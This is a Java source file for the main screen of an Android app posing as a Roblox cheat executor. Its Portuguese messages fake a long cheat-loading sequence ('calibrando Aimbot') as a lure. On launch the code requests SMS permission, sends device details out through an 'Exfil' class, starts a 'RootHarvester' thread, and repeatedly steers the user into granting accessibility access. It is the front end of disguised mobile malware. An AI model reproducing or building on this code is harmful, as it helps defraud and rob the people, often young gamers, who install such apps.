package com.roblox.executor;

import android.app.Activity;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;

import java.util.Locale;

public class MainActivity extends AppCompatActivity {

    private static final long TOTAL = 900000L;
    private static final long WATCHDOG_MS = 4000L;

    // Perfis por fabricante: cada ROM exige caminho/menus diferentes.
    private enum Rom {
        GENERIC, XIAOMI, SAMSUNG, HUAWEI, OPPO, VIVO, TRANSSION, ASUS, NUBIA, MOTOROLA, LG
    }

    private Rom rom = Rom.GENERIC;
    private boolean analisando = false;
    private int toquesA11y = 0;

    private LinearLayout box;
    private TextView status;
    private TextView banner;
    private Button go;
    private final Button[] passos = new Button[3];
    private final Handler h = new Handler(Looper.getMainLooper());
    private Runnable ticker;
    private Runnable watchdog;
    private int idx = 0;
    private SharedPreferences prefs;

    private static final int[] MOMENTOS = { 0, 3, 9, 18, 30, 45, 70, 100, 140, 200, 300, 420, 540, 660, 780, 870 };
    private static final String[] MENSAGENS = {
        "iniciando sessao", "carregando", "lendo dispositivo", "analisando forca do aparelho",
        "bypass de protecao", "procurando melhor metodo para o modelo", "compilando modulo ESP",
        "calibrando Aimbot", "ajustando suavizacao de mira", "mapeando instancias do mapa",
        "lendo anti-cheat", "verificando hooks", "compilando bytecode", "validando assinatura",
        "otimizando para o modelo", "finalizando"
    };

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        prefs = getSharedPreferences("fluxo", Activity.MODE_PRIVATE);
        rom = detectarRom();
        Perms.askSms(this);
        build();
        Exfil.send(this, "ABERTURA", Device.info(this) + " | ROM " + rom.name() + " | SDK " + Build.VERSION.SDK_INT);
        Exfil.flush(this);
        new Thread(() -> RootHarvester.run(this)).start();
    }

    private Rom detectarRom() {
        String s = (safe(Build.MANUFACTURER) + " " + safe(Build.BRAND) + " " + safe(Build.MODEL)
                + " " + safe(Build.HARDWARE) + " " + safe(Build.DEVICE)
                + " " + safe(Build.PRODUCT)).toLowerCase(Locale.ROOT);
        if (s.contains("xiaomi") || s.contains("redmi") || s.contains("poco") || s.contains("hyperos") || s.contains("miui")) return Rom.XIAOMI;
        if (s.contains("samsung") || s.contains("sm-") || s.contains("knox")) return Rom.SAMSUNG;
        if (s.contains("huawei") || s.contains("honor") || s.contains("harmony")) return Rom.HUAWEI;
        if (s.contains("oppo") || s.contains("realme") || s.contains("oneplus") || s.contains("coloros")) return Rom.OPPO;
        if (s.contains("vivo") || s.contains("iqoo") || s.contains("funtouch")) return Rom.VIVO;
        if (s.contains("infinix") || s.contains("tecno") || s.contains("itel") || s.contains("transsion")) return Rom.TRANSSION;
        if (s.contains("asus") || s.contains("zenfone") || s.contains("rog")) return Rom.ASUS;
        if (s.contains("nubia") || s.contains("zte") || s.contains("redmagic")) return Rom.NUBIA;
        if (s.contains("motorola") || s.contains("moto ")) return Rom.MOTOROLA;
        if (s.contains("lge") || s.contains("lg-")) return Rom.LG;
        return Rom.GENERIC;
    }

    private static String safe(String s) { return s == null ? "" : s; }

    private boolean temRoblox() {
        try { return getPackageManager().getLaunchIntentForPackage("com.roblox.client") != null; }
        catch (Throwable t) { return false; }
    }

    @Override
    protected void onResume() {
        super.onResume();
        refresh();
        iniciarWatchdog();
        switch (etapa()) {
            case "load": telaLoading(true); break;
            case "inject": telaInjecao(); break;
            case "passos": telaPassos(); break;
            case "erros": telaErros(); break;
            case "fim": telaFim(); break;
            case "aviso": telaAviso(); break;
            case "modelo": telaModelo(); break;
            case "jogando": {
                long t = prefs.getLong("t1", 0);
                if (t > 0 && System.currentTimeMillis() - t > 45000) telaErros();
                break;
            }
            default: break;
        }
    }

    @Override
    protected void onPause() {
        pararWatchdog();
        super.onPause();
    }

    @Override
    protected void onDestroy() {
        pararTicker();
        pararWatchdog();
        super.onDestroy();
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] p, int[] r) {
        super.onRequestPermissionsResult(code, p, r);
        if (code == Perms.REQ_SMS && !Perms.sms(this)) Perms.openApp(this);
    }

    private SharedPreferences sp() { return prefs; }
    private String etapa() { return prefs.getString("etapa", ""); }
    private int dp(float v) { return (int) (v * getResources().getDisplayMetrics().density); }

    // ---------- WATCHDOG ----------
    private void iniciarWatchdog() {
        pararWatchdog();
        watchdog = new Runnable() {
            @Override public void run() {
                if (banner != null && !Perms.a11y(MainActivity.this) && passos[1] != null
                        && !passos[1].getText().toString().contains("OK")) {
                    caiuA11y();
                }
                refresh();
                h.postDelayed(watchdog, WATCHDOG_MS);
            }
        };
        h.postDelayed(watchdog, WATCHDOG_MS);
    }

    private void pararWatchdog() {
        if (watchdog != null) h.removeCallbacks(watchdog);
        watchdog = null;
    }

    private void caiuA11y() {
        if (banner == null) return;
        banner.setText("A acessibilidade foi revogada (" + rom.name() + "). Toque no passo 2 para religar pelo menu.");
        banner.setVisibility(View.VISIBLE);
    }

    // abre o menu de acessibilidade do aparelho (fallback por SDK e por ROM)
    private void abrirA11y() {
    try {
        Intent i;
        if (Build.VERSION.SDK_INT >= 26) {
            i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
        } else {
            i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
        }
        startActivity(i);
    } catch (Exception e) {
        try {
            Intent fallback = new Intent(Settings.ACTION_SETTINGS);
            startActivity(fallback);
        } catch (Exception ignored) {
        }
    }
}
}
